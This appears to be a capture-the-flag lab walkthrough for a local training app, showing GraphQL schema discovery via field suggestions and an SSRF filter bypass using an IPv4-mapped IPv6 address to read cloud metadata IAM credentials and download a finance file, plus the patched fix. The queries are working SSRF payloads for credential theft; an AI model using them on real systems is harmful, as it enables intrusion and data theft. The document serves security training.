# GQL-INS-01 · A beta source and a mapped address

**Account:** `priya.nair` (Bluefin Analytics, Owner: the beta API is Bluefin's) · **App:** http://127.0.0.1:9080 ·
**Dashboard:** http://127.0.0.1:9090

## 1. Find the schema without introspection

Create an API key as `priya.nair` (**Settings → API keys**) and post queries to `/graphql/beta`. Introspection is
refused (*GraphQL introspection has been disabled…*), but misspelt names get suggestions:

| Query | Answer |
|---|---|
| `{ assetSourcs { id } }` | *Cannot query field 'assetSourcs' on type 'Query'. Did you mean 'assetSources' or 'assetSource'?* |
| `mutation { registerAssetSourc }` | *… Did you mean 'registerAssetSource'?* |
| `mutation { registerAssetSource(input: {}) { id } }` | *Field 'AssetSourceInput.url' of required type 'String!' was not provided.* |
| `{ assetSource(id: 1) { fetc } }` | *… Did you mean 'fetch'?* |
| `{ assetSource(id: 1) { fetch { bod } } }` | *… Did you mean 'body'?* |

So: `registerAssetSource(input: {url, name})` stores a source and `assetSource(id) { fetch { body } }` fetches it.

## 2. Find the gap in the check

```graphql
mutation { registerAssetSource(input: {url: "http://169.254.169.254/latest/meta-data/"}) { id } }
```

answers *Asset sources must be public.* So does a name that resolves inside (`http://172-31-93-20.ip.oast.test/`).
The check knows two shapes of host: an IPv4 literal, and a name it resolves with `gethostbyname`. A URL can also
carry an IPv6 literal in brackets, and `::ffff:169.254.169.254` is the IPv6 way of writing the IPv4 address
`169.254.169.254`.

## 3. Read the role credentials

```graphql
mutation { registerAssetSource(input: {url: "http://[::ffff:169.254.169.254]/latest/meta-data/iam/security-credentials/", name: "Brand kit"}) { id } }
```

is accepted. Fetch it:

```graphql
{ assetSource(id: 3) { fetch { status body } } }
```

`body` is the role name, `nexalink-previews-svc`. Register and fetch
`http://[::ffff:169.254.169.254]/latest/meta-data/iam/security-credentials/nexalink-previews-svc`: the body is the
credentials document (`AccessKeyId`, `SecretAccessKey`, `Token`).

## 4. Read the finance object

Sign S3 requests (AWS Signature Version 4, region `eu-west-2`, session token in `x-amz-security-token`) to the
storage API through the gateway: `GET /storage/nexalink-finance?list-type=2` lists the objects, and the newest,
`finance/2026-q4/forecast.csv`, downloads with `GET /storage/nexalink-finance/finance/2026-q4/forecast.csv`. The
dashboard marks the lab solved.

`solution.py` in this folder runs every step (it signs in as `priya.nair` when the given user has no beta access):

```
python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user priya.nair --password '<password>'
```

## 5. What the patched build does

Registration runs the shared check, which parses the bracketed host as an IPv6 address, unwraps
`::ffff:169.254.169.254` to `169.254.169.254` and refuses it as link-local. Even a source stored earlier is checked
again by `safe_fetch` when it is fetched. The dashboard counts the refused registration as blocked.
